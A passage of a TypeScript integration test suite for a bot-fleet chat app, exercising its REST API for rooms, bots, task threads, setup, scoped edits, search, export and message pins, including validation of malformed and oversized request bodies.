      const claude = (await api("GET", "/api/instances")).body.instances.find((i: { instanceId: string }) => i.instanceId === "claude");
      await api("PATCH", `/api/bots/${bot.id}`, { modelSelection: { instanceId: "claude", model: claude.models.default } });
      await api("PATCH", `/api/groups/${room.id}/setup`, { action: "skip" });
      await api("PATCH", `/api/groups/${room.id}`, { defaultResponder: { kind: "member", botId: bot.id } });

      expect((await quiesce("POST", "?drain=1&timeoutMs=60000")).status).toBe(200);
      // A person's room message lands in the room; the member's reply waits.
      expect((await api("POST", `/api/groups/${room.id}/messages`, { text: "Held until the update" })).status).toBe(202);
      await expect.poll(async () => (await runtime()).drain?.held.rooms, SLOW).toBe(1);
      expect(await busy()).toBe(false);
      // Held is not in flight, and is not a live room turn to wait for.
      await expect.poll(async () => (await runtime()).drain?.inFlight, SLOW).toBe(0);
      expect((await runtime()).drain?.rooms).toBe(0);

      // The fence carries the round for the restart.
      const fenced = await quiesce("POST");
      expect(fenced.status).toBe(200);
      const saved: { rooms: Array<{ groupId: string; botId: string }> } = JSON.parse(readFileSync(carrier, "utf8"));
      expect(saved.rooms).toEqual([expect.objectContaining({ groupId: room.id, botId: bot.id })]);

      // No restart came: standing down puts the round back and the member answers.
      expect((await quiesce("DELETE")).status).toBe(200);
      await expect.poll(() => existsSync(carrier), SLOW).toBe(false);
      await expect.poll(busy, SLOW).toBe(true);

      // That answer is a live room turn: the one thing the updater still
      // waits for before it forces (read off the room's speaker).
      expect((await quiesce("POST", "?drain=1&timeoutMs=60000")).status).toBe(200);
      await expect.poll(async () => (await runtime()).drain?.rooms, SLOW).toBe(1);
      expect((await quiesce("DELETE")).status).toBe(200);
    } finally {
      await quiesce("DELETE");
      await api("POST", `/api/bots/${bot.id}/interrupt`, { threadId: bot.threadId });
      await api("POST", `/api/groups/${room.id}/interrupt`, {});
      await expect.poll(busy, SLOW).toBe(false);
      await api("DELETE", `/api/groups/${room.id}`);
      await api("DELETE", `/api/bots/${bot.id}`);
      rmSync(carrier, { force: true });
    }
  }, 120_000);

  it("serves packaged UI assets and preserves API 404s", async () => {
    const root = await fetch(`${BASE}/`);
    expect(root.status).toBe(200);
    expect(root.headers.get("content-type")).toBe("text/html");
    expect(await root.text()).toContain("Packaged BotFleet");

    const asset = await fetch(`${BASE}/assets/smoke.css`);
    expect(asset.status).toBe(200);
    expect(asset.headers.get("content-type")).toBe("text/css");
    expect(await asset.text()).toContain("color: white");

    const spa = await fetch(`${BASE}/settings/desktop`);
    expect(spa.status).toBe(200);
    expect(spa.headers.get("content-type")).toBe("text/html");
    expect(await spa.text()).toContain("Packaged BotFleet");

    const unknownApi = await api("GET", "/api/not-a-real-route");
    expect(unknownApi.status).toBe(404);
    expect(unknownApi.body.error).toContain("/api/not-a-real-route");
  });

  it("rejects malformed and oversized JSON bodies without hanging", async () => {
    const malformed = await fetch(`${BASE}/api/config`, {
      method: "PUT",
      headers: { "content-type": "application/json" },
      body: "{",
    });
    expect(malformed.status).toBe(400);
    expect(await malformed.json()).toEqual({ error: "invalid JSON body" });

    const oversized = await fetch(`${BASE}/api/config`, {
      method: "PUT",
      headers: { "content-type": "application/json" },
      body: JSON.stringify({ profile: { name: "x".repeat(1_000_001) } }),
    });
    expect(oversized.status).toBe(413);
    expect(await oversized.json()).toEqual({ error: "body too large" });

    expect((await fetch(`${BASE}/api/health`)).status).toBe(200);
  });

  it("seeds one starter bot with its greeting", async () => {
    const { status, body } = await api("GET", "/api/bots");
    expect(status).toBe(200);
    expect(body.bots.length).toBeGreaterThanOrEqual(1);
    if (body.bots[0].messages.length < 2) console.log("MESSAGES:", body.bots[0].messages); expect(body.bots[0].messages.length).toBeGreaterThanOrEqual(2);
  });

  it("projects privacy-safe live team-map metadata", async () => {
    const response = await api("GET", "/api/team-map");
    expect(response.status).toBe(200);
    expect(response.body).toMatchObject({ collaborations: expect.any(Array), queued: [], running: [] });
    for (const collaboration of response.body.collaborations) {
      expect(collaboration).toEqual({
        groupId: expect.any(String),
        botIds: [expect.any(String), expect.any(String)],
        lastAt: expect.any(Number),
      });
    }
    expect(JSON.stringify(response.body)).not.toContain("messages");
    expect(JSON.stringify(response.body)).not.toContain("prompt");
  });

  it("rejects non-object bot and channel create bodies without writing records", async () => {
    const before = await api("GET", "/api/bots?messages=0");
    for (const path of ["/api/bots", "/api/groups"]) {
      for (const body of ["null", "[]"]) {
        const response = await fetch(`${BASE}${path}`, {
          method: "POST",
          headers: { "content-type": "application/json" },
          body,
        });
        expect(response.status).toBe(400);
        expect(await response.json()).toMatchObject({ error: expect.stringMatching(/JSON object/) });
      }
    }
    const after = await api("GET", "/api/bots?messages=0");
    expect(after.body.bots).toHaveLength(before.body.bots.length);
    expect(after.body.groups).toHaveLength(before.body.groups.length);
  });

  it("advertises file comments and conditional recording reviews with or without transcripts", async () => {
    const bot = (await api("POST", "/api/bots")).body.bot;
    const room = (await api("POST", "/api/groups", { name: "Documents", memberIds: [bot.id] })).body.group;
    try {
      for (const path of ["/api/bots?messages=0", "/api/bots?messages=1", "/api/bots"]) {
        const { body } = await api("GET", path);
        expect(body.supportsScopedRecordingReview).toBe(true);
        expect(body.bots).toContainEqual(expect.objectContaining({ id: bot.id, supportsFileComments: true }));
        expect(body.groups).toContainEqual(expect.objectContaining({ id: room.id, supportsFileComments: true }));
      }
    } finally {
      await api("DELETE", "/api/groups/" + room.id);
      await api("DELETE", "/api/bots/" + bot.id);
    }
  });

  it("adds and removes room members through PATCH", async () => {
    const [first, second, third] = await Promise.all([
      api("POST", "/api/bots"),
      api("POST", "/api/bots"),
      api("POST", "/api/bots"),
    ]).then((created) => created.map((response) => response.body.bot));
    const room = (await api("POST", "/api/groups", { name: "Roster", memberIds: [first.id, second.id] })).body.group;
    try {
      const added = await api("PATCH", `/api/groups/${room.id}`, { memberIds: [first.id, second.id, third.id] });
      expect(added.status).toBe(200);
      expect(added.body.group.memberIds).toEqual([first.id, second.id, third.id]);

      const removed = await api("PATCH", `/api/groups/${room.id}`, { memberIds: [third.id] });
      expect(removed.status).toBe(200);
      expect(removed.body.group.memberIds).toEqual([third.id]);

      const state = (await api("GET", "/api/bots")).body;
      expect(state.groups.find((group: { id: string }) => group.id === room.id).memberIds).toEqual([third.id]);
    } finally {
      await api("DELETE", `/api/groups/${room.id}`);
      for (const bot of [first, second, third]) await api("DELETE", `/api/bots/${bot.id}`);
    }
  });

  it("persists room avatarCrop the same way bot avatars do", async () => {
    const bot = (await api("POST", "/api/bots")).body.bot;
    const room = (await api("POST", "/api/groups", { name: "Crop", memberIds: [bot.id] })).body.group;
    try {
      const cropped = await api("PATCH", `/api/groups/${room.id}`, { avatarCrop: "rounded" });
      expect(cropped.status).toBe(200);
      expect(cropped.body.group.avatarCrop).toBe("rounded");
      const cleared = await api("PATCH", `/api/groups/${room.id}`, { avatarCrop: null });
      expect(cleared.status).toBe(200);
      expect(cleared.body.group.avatarCrop).toBeNull();
      const bad = await api("PATCH", `/api/groups/${room.id}`, { avatarCrop: "hexagon" });
      expect(bad.status).toBe(400);
      expect(bad.body.error).toMatch(/avatarCrop must be mascot, circle, rounded, or square/);
    } finally {
      await api("DELETE", `/api/groups/${room.id}`);
      await api("DELETE", `/api/bots/${bot.id}`);
    }
  });

  it("refuses to empty a room's roster", async () => {
    const bot = (await api("POST", "/api/bots")).body.bot;
    const room = (await api("POST", "/api/groups", { name: "Never empty", memberIds: [bot.id] })).body.group;
    try {
      for (const memberIds of [[], ["no-such-bot"]]) {
        const attempted = await api("PATCH", `/api/groups/${room.id}`, { memberIds });
        expect(attempted.status).toBe(400);
        expect(attempted.body.error).toMatch(/at least one bot|unknown room member/i);
      }
      const state = (await api("GET", "/api/bots")).body;
      expect(state.groups.find((group: { id: string }) => group.id === room.id).memberIds).toEqual([bot.id]);
    } finally {
      await api("DELETE", `/api/groups/${room.id}`);
      await api("DELETE", `/api/bots/${bot.id}`);
    }
  });

  it("deduplicates repeated room members while preserving their first-seen order", async () => {
    const [first, second] = await Promise.all([api("POST", "/api/bots"), api("POST", "/api/bots")]).then(
      (created) => created.map((response) => response.body.bot),
    );
    const room = (await api("POST", "/api/groups", { name: "Unique roster", memberIds: [first.id] })).body.group;
    try {
      const patched = await api("PATCH", `/api/groups/${room.id}`, {
        memberIds: [second.id, first.id, second.id, first.id],
      });
      expect(patched.status).toBe(200);
      expect(patched.body.group.memberIds).toEqual([second.id, first.id]);
    } finally {
      await api("DELETE", `/api/groups/${room.id}`);
      for (const bot of [first, second]) await api("DELETE", `/api/bots/${bot.id}`);
    }
  });

  it("keeps direct-message channels a fixed pair at the API boundary", async () => {
    const attempted = await api("PATCH", "/api/groups/test-dm", { memberIds: ["test-bot-a"] });
    expect(attempted.status).toBe(400);
    expect(attempted.body.error).toMatch(/direct-message.*members/i);
    const state = await api("GET", "/api/bots");
    const dm = state.body.groups.find((group: { id: string }) => group.id === "test-dm");
    expect(dm.memberIds).toEqual(["test-bot-a", "test-bot-b"]);
  });

  it("hands the lead to a remaining member when the lead leaves the room", async () => {
    const [lead, other] = await Promise.all([api("POST", "/api/bots"), api("POST", "/api/bots")]).then((created) =>
      created.map((response) => response.body.bot),
    );
    const room = (await api("POST", "/api/groups", { name: "Handover", memberIds: [lead.id, other.id] })).body.group;
    try {
      expect(room.defaultResponder).toEqual({ kind: "member", botId: lead.id });
      const patched = await api("PATCH", `/api/groups/${room.id}`, { memberIds: [other.id] });
      expect(patched.status).toBe(200);
      expect(patched.body.group.defaultResponder).toEqual({ kind: "member", botId: other.id });
    } finally {
      await api("DELETE", `/api/groups/${room.id}`);
      for (const bot of [lead, other]) await api("DELETE", `/api/bots/${bot.id}`);
    }
  });

  it("persists room setup and blocks the first message until it is finished", async () => {
    const bot = (await api("GET", "/api/bots")).body.bots[0];
    const created = await api("POST", "/api/groups", { name: "Setup probe", memberIds: [bot.id] });
    expect(created.status).toBe(201);
    const group = created.body.group;
    try {
      expect(group).toMatchObject({ setupCompletedAt: null, setupSkippedAt: null, messages: [] });
      const blocked = await api("POST", `/api/groups/${group.id}/messages`, { text: "before setup" });
      expect(blocked.status).toBe(409);
      expect((await api("GET", "/api/bots")).body.groups.find((candidate: { id: string }) => candidate.id === group.id).messages).toHaveLength(0);

      const invalid = await api("PATCH", `/api/groups/${group.id}/setup`, {
        action: "complete",
        cwd: null,
        bulletin: "",
        defaultResponder: { kind: "member", botId: "missing" },
      });
      expect(invalid.status).toBe(400);

      const completed = await api("PATCH", `/api/groups/${group.id}/setup`, {
        action: "complete",
        cwd: null,
        bulletin: "shared brief",
        defaultResponder: { kind: "member", botId: bot.id },
      });
      expect(completed.status).toBe(200);
      expect(completed.body.group).toMatchObject({ bulletin: "shared brief", setupCompletedAt: expect.any(Number) });
      expect((await api("GET", "/api/bots")).body.groups.find((candidate: { id: string }) => candidate.id === group.id)).toMatchObject({
        bulletin: "shared brief",
        setupSkippedAt: null,
      });
    } finally {
      await api("DELETE", `/api/groups/${group.id}`);
    }
  });

  it("creates an MCP-ready channel in one request without exposing partial setup", async () => {
    const bot = (await api("GET", "/api/bots?messages=0")).body.bots[0];
    const created = await api("POST", "/api/groups", {
      name: "Atomic setup",
      memberIds: [bot.id],
      section: "Work",
      setup: {
        bulletin: "Keep updates concise.",
        defaultResponder: { kind: "mentions" },
      },
    });
    expect(created.status).toBe(201);
    const group = created.body.group;
    try {
      expect(group).toMatchObject({
        name: "Atomic setup",
        memberIds: [bot.id],
        section: "Work",
        bulletin: "Keep updates concise.",
        defaultResponder: { kind: "mentions" },
        setupSkippedAt: null,
      });
      expect(group.setupCompletedAt).toEqual(expect.any(Number));
      expect((await api("POST", `/api/groups/${group.id}/messages`, { text: "A quiet update" })).status).toBe(202);
    } finally {
      await api("POST", `/api/groups/${group.id}/interrupt`, {});
      await api("DELETE", `/api/groups/${group.id}`);
    }
  });

  it("rejects an entire channel roster when any requested member is unknown", async () => {
    const bot = (await api("GET", "/api/bots?messages=0")).body.bots[0];
    const before = (await api("GET", "/api/bots?messages=0")).body.groups.length;
    const rejectedCreate = await api("POST", "/api/groups", {
      name: "No partial roster",
      memberIds: [bot.id, "missing-bot"],
    });
    expect(rejectedCreate.status).toBe(400);
    expect(rejectedCreate.body.error).toContain("missing-bot");
    expect((await api("GET", "/api/bots?messages=0")).body.groups).toHaveLength(before);

    const room = (await api("POST", "/api/groups", { name: "Stable roster", memberIds: [bot.id] })).body.group;
    try {
      const rejectedPatch = await api("PATCH", `/api/groups/${room.id}`, {
        memberIds: [bot.id, "missing-bot"],
      });
      expect(rejectedPatch.status).toBe(400);
      const reread = (await api("GET", "/api/bots?messages=0")).body.groups.find(
        (candidate: { id: string }) => candidate.id === room.id,
      );
      expect(reread.memberIds).toEqual([bot.id]);
    } finally {
      await api("DELETE", `/api/groups/${room.id}`);
    }
  });

  it("creates, switches, renames and deletes independent channel tasks", async () => {
    const bot = (await api("POST", "/api/bots")).body.bot;
    const room = (await api("POST", "/api/groups", { name: "Parallel work", memberIds: [bot.id] })).body.group;
    try {
      expect(room.tasks).toHaveLength(1);
      expect(room.tasks[0].threadId).toBe(room.threadId);
      expect(room.tasks[0].lastActivity).toEqual(expect.any(Number));
      const listed = (await api("GET", "/api/bots?messages=0")).body.groups.find(
        (candidate: { id: string }) => candidate.id === room.id,
      );
      expect(listed.tasks[0]).toEqual(
        expect.objectContaining({ threadId: room.threadId, lastActivity: expect.any(Number) }),
      );
      const originalThread = room.threadId;

      const created = await api("POST", `/api/groups/${room.id}/tasks`, { title: "Launch plan" });
      expect(created.status).toBe(201);
      expect(created.body.group.threadId).toBe(created.body.task.threadId);
      expect(created.body.group.messages).toEqual([]);
      expect(created.body.group.tasks).toHaveLength(2);

      const newThread = created.body.task.threadId;
      const renamed = await api("PATCH", `/api/groups/${room.id}/tasks/${newThread}`, {
        title: "Release plan",
      });
      expect(renamed.status).toBe(200);
      expect(renamed.body.task.title).toBe("Release plan");

      const switched = await api("POST", `/api/groups/${room.id}/tasks/${originalThread}`);
      expect(switched.status).toBe(200);
      expect(switched.body.group.threadId).toBe(originalThread);
      expect(switched.body.group.tasks.find((task: { threadId: string }) => task.threadId === newThread).title).toBe("Release plan");

      const removed = await api("DELETE", `/api/groups/${room.id}/tasks/${newThread}`);
      expect(removed.status).toBe(200);
      expect(removed.body.group.tasks).toHaveLength(1);
      expect((await api("DELETE", `/api/groups/${room.id}/tasks/${originalThread}`)).status).toBe(400);
      expect((await api("POST", `/api/groups/${room.id}/tasks/missing-thread`)).status).toBe(404);
    } finally {
      await api("DELETE", `/api/groups/${room.id}`);
      await api("DELETE", `/api/bots/${bot.id}`);
    }
  });

  it("rejects null and array task, channel, and bot mutation bodies", async () => {
    const bot = (await api("POST", "/api/bots")).body.bot;
    const room = (await api("POST", "/api/groups", { name: "Object bodies", memberIds: [bot.id] })).body.group;
    try {
      const routes = [
        ["POST", `/api/groups/${room.id}/tasks`],
        ["PATCH", `/api/groups/${room.id}/tasks/${room.threadId}`],
        ["PATCH", `/api/groups/${room.id}`],
        ["PATCH", `/api/bots/${bot.id}`],
      ] as const;
      for (const [method, path] of routes) {
        for (const body of ["null", "[]"]) {
          const response = await fetch(`${BASE}${path}`, {
            method,
            headers: { "content-type": "application/json" },
            body,
          });
          expect(response.status).toBe(400);
          expect(await response.json()).toEqual({ error: "body must be a JSON object" });
        }
      }
    } finally {
      await api("DELETE", `/api/groups/${room.id}`);
      await api("DELETE", `/api/bots/${bot.id}`);
    }
  });

  it("keeps bot-to-bot channels single-threaded and blocks task changes on an open approval", async () => {
    const dm = await api("POST", "/api/groups/test-dm/tasks", {});
    expect(dm.status).toBe(400);
    expect(dm.body.error).toMatch(/one canonical conversation/i);

    const blocked = await api("POST", "/api/groups/test-stranded-room/tasks", {});
    expect(blocked.status).toBe(409);
    expect(blocked.body.error).toMatch(/waiting on you/i);
  });

  it("refuses scoped room edits for direct messages and rooms waiting on an approval", async () => {
    const state = (await api("GET", "/api/bots?messages=0")).body;
    for (const [id, status, supported] of [["test-dm", 400, false], ["test-stranded-room", 409, true]] as const) {
      const room = state.groups.find((group: { id: string }) => group.id === id);
      if (supported) expect(room).toMatchObject({ supportsScopedRoomEdits: true, roomEditsBlocked: true });
      else expect(room).not.toHaveProperty("supportsScopedRoomEdits");
      const result = await api("PATCH", `/api/groups/${id}`, {
        roomEdit: { threadId: room.threadId, createdAt: room.createdAt, expectedName: room.name, name: "Blocked" },
      });
      expect(result.status).toBe(status);
    }
  });

  it("keeps direct-message channels folderless at the API boundary", async () => {
    const attempted = await api("PATCH", "/api/groups/test-dm", { cwd: home });
    expect(attempted.status).toBe(400);
    expect(attempted.body.error).toMatch(/direct-message.*working folder/i);
    const state = await api("GET", "/api/bots");
    expect(state.body.groups.find((group: { id: string }) => group.id === "test-dm")).not.toHaveProperty("cwd");
    expect((await api("DELETE", "/api/groups/test-dm")).status).toBe(200);
  });

  it("rejects working-folder changes after a room has pinned its first turn", async () => {
    const attempted = await api("PATCH", "/api/groups/test-pinned-room", { cwd: home });
    expect(attempted.status).toBe(409);
    expect(attempted.body.error).toMatch(/fixed after its first turn/i);
    const state = await api("GET", "/api/bots");
    expect(state.body.groups.find((group: { id: string }) => group.id === "test-pinned-room")).not.toHaveProperty("cwd");
    expect((await api("DELETE", "/api/groups/test-pinned-room")).status).toBe(200);
  });

  it("renames rooms through a bounded non-empty name", async () => {
    const bot = (await api("POST", "/api/bots")).body.bot;
    const room = (await api("POST", "/api/groups", { name: "Old room", memberIds: [bot.id] })).body.group;
    try {
      const renamed = await api("PATCH", `/api/groups/${room.id}`, { name: "  Project Atlas  " });
      expect(renamed.status).toBe(200);
      expect(renamed.body.group.name).toBe("Project Atlas");

      for (const name of ["", "   ", 42, "x".repeat(101)]) {
        expect((await api("PATCH", `/api/groups/${room.id}`, { name })).status).toBe(400);
      }

      const state = (await api("GET", "/api/bots")).body;
      expect(state.groups.find((group: { id: string }) => group.id === room.id).name).toBe("Project Atlas");
    } finally {
      await api("DELETE", `/api/groups/${room.id}`);
      await api("DELETE", `/api/bots/${bot.id}`);
    }
  });

  it("compares scoped room renames before persisting and broadcasting the update", async () => {
    const bot = (await api("POST", "/api/bots")).body.bot;
    const room = (await api("POST", "/api/groups", { name: "Before", memberIds: [bot.id] })).body.group;
    const path = `/api/groups/${room.id}`;
    const roomEdit = { threadId: room.threadId, createdAt: room.createdAt, expectedName: "Before", name: "After" };
    const stream = await openSse(`${BASE}/api/events`);
    try {
      expect(room).toMatchObject({ supportsScopedRoomEdits: true, roomEditsBlocked: false });
      expect((await api("PATCH", path, { roomEdit, bulletin: "Mixed patch" })).status).toBe(400);
      expect((await api("PATCH", path, { roomEdit: { ...roomEdit, name: "Bad\0Name" } })).status).toBe(400);
      expect((await api("PATCH", path, { roomEdit: { ...roomEdit, expectedName: "x".repeat(16_385) } })).status).toBe(400);
      expect((await api("PATCH", path, { roomEdit: { ...roomEdit, createdAt: room.createdAt + 1 } })).status).toBe(409);
      expect((await api("PATCH", path, { roomEdit: { ...roomEdit, threadId: "stale-thread" } })).status).toBe(409);
      const accepted = await api("PATCH", path, { roomEdit });
      expect(accepted.status).toBe(200);
      expect(accepted.body.group).toMatchObject({ name: "After", defaultResponder: room.defaultResponder });
      const frame = await stream.until((frame) => frame.kind === "group" && frame.group.id === room.id && frame.group.name === "After");
      expect(frame.group).toMatchObject({ supportsScopedRoomEdits: true, roomEditsBlocked: false });
      expect((await api("PATCH", path, { roomEdit: { ...roomEdit, name: "Late write" } })).status).toBe(409);
      const state = (await api("GET", "/api/bots?messages=0")).body;
      expect(state.groups.find((group: { id: string }) => group.id === room.id)).toMatchObject({ name: "After", bulletin: "" });
    } finally {
      stream.close();
      await api("DELETE", path);
      await api("DELETE", `/api/bots/${bot.id}`);
    }
  });

  it("compares scoped room responder edits against the live roster and rejects unavailable members", async () => {
    const first = (await api("POST", "/api/bots")).body.bot;
    const second = (await api("POST", "/api/bots")).body.bot;
    const room = (await api("POST", "/api/groups", { name: "Routing", memberIds: [first.id, second.id] })).body.group;
    const path = `/api/groups/${room.id}`;
    const roomEdit = {
      threadId: room.threadId,
      createdAt: room.createdAt,
      expectedMemberIds: room.memberIds,
      expectedDefaultResponder: room.defaultResponder,
      defaultResponder: { kind: "member", botId: second.id },
    };
    try {
      expect((await api("PATCH", path, { roomEdit: { ...roomEdit, expectedMemberIds: [second.id, first.id] } })).status).toBe(409);
      expect((await api("PATCH", path, { roomEdit: { ...roomEdit, defaultResponder: { kind: "member", botId: "missing-bot" } } })).status).toBe(400);
      expect((await api("PATCH", `/api/bots/${second.id}`, { off: true })).body.bot.off).toBe(true);
      expect((await api("PATCH", path, { roomEdit })).status).toBe(400);
      expect((await api("PATCH", `/api/bots/${second.id}`, { off: false, hidden: true })).body.bot.hidden).toBe(true);
      expect((await api("PATCH", path, { roomEdit })).status).toBe(400);
      expect((await api("PATCH", `/api/bots/${second.id}`, { hidden: false })).status).toBe(200);
      const changed = await api("PATCH", path, { roomEdit });
      expect(changed.status).toBe(200);
      expect(changed.body.group).toMatchObject({ memberIds: room.memberIds, defaultResponder: roomEdit.defaultResponder });
      expect((await api("PATCH", path, { roomEdit: { ...roomEdit, defaultResponder: { kind: "everyone" } } })).status).toBe(409);
      const state = (await api("GET", "/api/bots?messages=0")).body;
      expect(state.groups.find((group: { id: string }) => group.id === room.id).defaultResponder).toEqual(roomEdit.defaultResponder);
      let expectedDefaultResponder = changed.body.group.defaultResponder;
      for (const kind of ["everyone", "mentions"]) {
        const updated = await api("PATCH", path, {
          roomEdit: { ...roomEdit, expectedDefaultResponder, defaultResponder: { kind } },
        });
        expect(updated.status).toBe(200);
        expect(updated.body.group.defaultResponder).toEqual({ kind });
        expectedDefaultResponder = updated.body.group.defaultResponder;
      }
    } finally {
      await api("DELETE", path);
      for (const bot of [first, second]) await api("DELETE", `/api/bots/${bot.id}`);
    }
  });

  it("describes the configured fleet, shadows included", async () => {
    const { status, body } = await api("GET", "/api/instances");
    expect(status).toBe(200);
    const ghost = body.instances.find((instance: { instanceId: string }) => instance.instanceId === "ghost");
    expect(ghost).toMatchObject({
      instanceId: "ghost",
      driverKind: "not-a-real-driver",
      displayName: "Ghost",
      snapshot: { state: "unavailable" },
    });
    expect(ghost.snapshot.reason).toContain("not-a-real-driver");
    expect(body.instances).toContainEqual(expect.objectContaining({
      instanceId: "claude",
      driverKind: "claudeAgent",
      displayName: "Fixture Claude",
    }));
  });

  it("searches transcripts and exports a conversation", async () => {
    const bot = (await api("POST", "/api/bots")).body.bot;
    // every new bot opens with a seeded greeting — a known searchable string
    const hits = await api("GET", "/api/search?q=nice%20to%20meet");
    expect(hits.status).toBe(200);
    const hit = hits.body.hits.find((h: { botId?: string }) => h.botId === bot.id);
    expect(hit).toMatchObject({
      botId: bot.id,
      threadId: bot.threadId,
      name: bot.name,
      kind: "text",
      onActivePath: true,
    });
    expect(hit.snippet.toLowerCase()).toContain("nice to meet");
    expect(hit.snippet.slice(hit.matchStart, hit.matchStart + hit.matchLength).toLowerCase()).toBe("nice to meet");
    expect((await api("GET", "/api/search?q=")).body.hits).toEqual([]);
    const scoped = await api("GET", `/api/search?q=nice%20to%20meet&threadId=${bot.threadId}`);
    expect(scoped.status).toBe(200);
    expect(scoped.body.hits.every((candidate: { threadId: string }) => candidate.threadId === bot.threadId)).toBe(true);
    expect((await api("GET", "/api/search?q=hello&threadId=missing-thread")).status).toBe(404);

    const markdown = await fetch(`${BASE}/api/threads/${bot.threadId}/export`);
    expect(markdown.status).toBe(200);
    expect(markdown.headers.get("content-type")).toContain("text/markdown");
    expect(markdown.headers.get("content-disposition")).toContain("attachment");
    const text = await markdown.text();
    expect(text).toContain("Nice to meet you");

    const asJson = await api("GET", `/api/threads/${bot.threadId}/export?format=json`);
    expect(asJson.status).toBe(200);
    expect(asJson.body.messages.length).toBeGreaterThan(0);
    expect(JSON.stringify(asJson.body)).not.toContain('"png"');
    expect((await api("GET", `/api/threads/${bot.threadId}/export?format=pdf`)).status).toBe(400);
    expect((await api("GET", "/api/threads/nope/export")).status).toBe(404);

    // one pinned message per thread: pin, round-trip, replace, clear; the
    // id is stored verbatim — resolution is the UI's job
    const pin = await api("PATCH", `/api/bots/${bot.id}`, { pinnedMessageId: "msg-abc_123" });
    expect(pin.status).toBe(200);
    expect(pin.body.bot).toMatchObject({ pinnedMessageId: "msg-abc_123" });
    const repin = await api("PATCH", `/api/bots/${bot.id}`, { pinnedMessageId: "msg-second" });
    expect(repin.body.bot).toMatchObject({ pinnedMessageId: "msg-second" });
    expect((await api("PATCH", `/api/bots/${bot.id}`, { pinnedMessageId: "not an id!" })).status).toBe(400);
    expect((await api("PATCH", `/api/bots/${bot.id}`, { pinnedMessageId: 42 })).status).toBe(400);
    const unpinned = await api("PATCH", `/api/bots/${bot.id}`, { pinnedMessageId: null });
    expect(unpinned.status).toBe(200);
    expect(unpinned.body.bot).not.toHaveProperty("pinnedMessageId");

    const room = (await api("POST", "/api/groups", { name: "Pins", memberIds: [bot.id] })).body.group;
    const roomPin = await api("PATCH", `/api/groups/${room.id}`, { pinnedMessageId: "msg-room_1" });
    expect(roomPin.status).toBe(200);
    expect(roomPin.body.group).toMatchObject({ pinnedMessageId: "msg-room_1" });
    const roomRepin = await api("PATCH", `/api/groups/${room.id}`, { pinnedMessageId: "msg-room_2" });
    expect(roomRepin.body.group).toMatchObject({ pinnedMessageId: "msg-room_2" });
    expect((await api("PATCH", `/api/groups/${room.id}`, { pinnedMessageId: "not an id!" })).status).toBe(400);
    expect((await api("PATCH", `/api/groups/${room.id}`, { pinnedMessageId: 42 })).status).toBe(400);
    const roomCleared = await api("PATCH", `/api/groups/${room.id}`, { pinnedMessageId: "" });
    expect(roomCleared.status).toBe(200);
    expect(roomCleared.body.group).not.toHaveProperty("pinnedMessageId");

    // deleted conversations drop out of search rather than 404ing it
    await api("DELETE", `/api/bots/${bot.id}`);
    const after = await api("GET", "/api/search?q=nice%20to%20meet");
    expect(after.body.hits.find((h: { botId?: string }) => h.botId === bot.id)).toBeUndefined();
  });

  it("scopes room message pins and stale unpin requests to the displayed conversation", async () => {
    const bot = (await api("POST", "/api/bots")).body.bot;
    const room = (await api("POST", "/api/groups", { name: "Exact pins", memberIds: [bot.id] })).body.group;
    const roomPath = `/api/groups/${room.id}`;
    const setPin = (threadId: string, pinnedMessageId: string | null, expectedPinnedMessageId: string | null) =>
      api("PATCH", `${roomPath}/message-pin`, { threadId, pinnedMessageId, expectedPinnedMessageId });
    const send = async (threadId: string, text: string): Promise<string> => {
      expect((await api("POST", `${roomPath}/messages`, { threadId, text })).status).toBe(202);
      const transcript = await api("GET", `/api/threads/${threadId}/messages`);
      return transcript.body.messages.find((message: { text?: string }) => message.text === text).id;
    };
    const switchRoom = (threadId: string) => api("POST", `${roomPath}/tasks/${threadId}`, {});
    try {
      expect(room.supportsScopedMessagePins).toBe(true);
      expect((await api("PATCH", `${roomPath}/setup`, { action: "skip" })).status).toBe(200);
      expect((await api("PATCH", roomPath, { defaultResponder: { kind: "mentions" } })).status).toBe(200);
      const firstThread: string = room.threadId;
      const first = await send(firstThread, "First message");
      const replacement = await send(firstThread, "Another message in the first conversation");
      expect(await setPin(firstThread, first, null)).toEqual({ status: 200, body: { ok: true } });
      expect((await setPin(firstThread, replacement, first)).status).toBe(200);
      expect((await setPin(firstThread, null, first)).status).toBe(409);
      expect((await setPin(firstThread, first, null)).status).toBe(409);

      const created = await api("POST", `${roomPath}/tasks`, { title: "Another conversation" });
      expect(created.status).toBe(201);
      const secondThread: string = created.body.task.threadId;
      const second = await send(secondThread, "Message in the second conversation");
      expect((await setPin(secondThread, first, null)).status).toBe(404);
      expect((await setPin(secondThread, second, null)).status).toBe(200);
      expect((await setPin(firstThread, null, replacement)).status).toBe(409);
      expect((await setPin(bot.threadId, null, second)).status).toBe(409);
      expect((await setPin(secondThread, null, replacement)).status).toBe(409);
      expect((await api("PATCH", `${roomPath}/message-pin`, { threadId: secondThread, pinnedMessageId: null })).status).toBe(400);

      expect((await switchRoom(firstThread)).body.group.pinnedMessageId).toBe(replacement);
      expect((await switchRoom(secondThread)).body.group.pinnedMessageId).toBe(second);
      const sse = await openSse(`${BASE}/api/events`);
      try {
        expect((await setPin(secondThread, null, second)).status).toBe(200);
        const cleared = await sse.until((frame) =>
          frame.kind === "group" && frame.group.id === room.id && frame.group.threadId === secondThread
            && frame.group.pinnedMessageId === null,
        );
        expect(cleared.group.pinnedMessageId).toBeNull();
      } finally {
        sse.close();
      }
      expect((await switchRoom(firstThread)).body.group.pinnedMessageId).toBe(replacement);
      expect((await switchRoom(secondThread)).body.group).not.toHaveProperty("pinnedMessageId");
    } finally {
      await api("DELETE", roomPath);
      await api("DELETE", `/api/bots/${bot.id}`);
    }
  });

  it("stores a room reply as a flat reference and rejects foreign targets", async () => {
    const bot = (await api("POST", "/api/bots")).body.bot;
    const foreign = (await api("POST", "/api/bots")).body.bot;
    const room = (await api("POST", "/api/groups", { name: "Reply room", memberIds: [bot.id] })).body.group;
    try {
      await api("PATCH", `/api/groups/${room.id}/setup`, { action: "skip" });
      await api("PATCH", `/api/groups/${room.id}`, { defaultResponder: { kind: "mentions" } });
      expect((await api("POST", `/api/groups/${room.id}/messages`, { text: "First thought" })).status).toBe(202);
      let current = (await api("GET", "/api/bots?messages=20")).body.groups.find(
        (candidate: { id: string }) => candidate.id === room.id,
      );
      const original = current.messages.at(-1);
      expect((await api("POST", `/api/groups/${room.id}/messages`, {
        text: "Following up",
        replyToId: original.id,
      })).status).toBe(202);
      current = (await api("GET", "/api/bots?messages=20")).body.groups.find(
        (candidate: { id: string }) => candidate.id === room.id,
      );
      expect(current.messages.at(-1)).toMatchObject({ text: "Following up", replyToId: original.id });
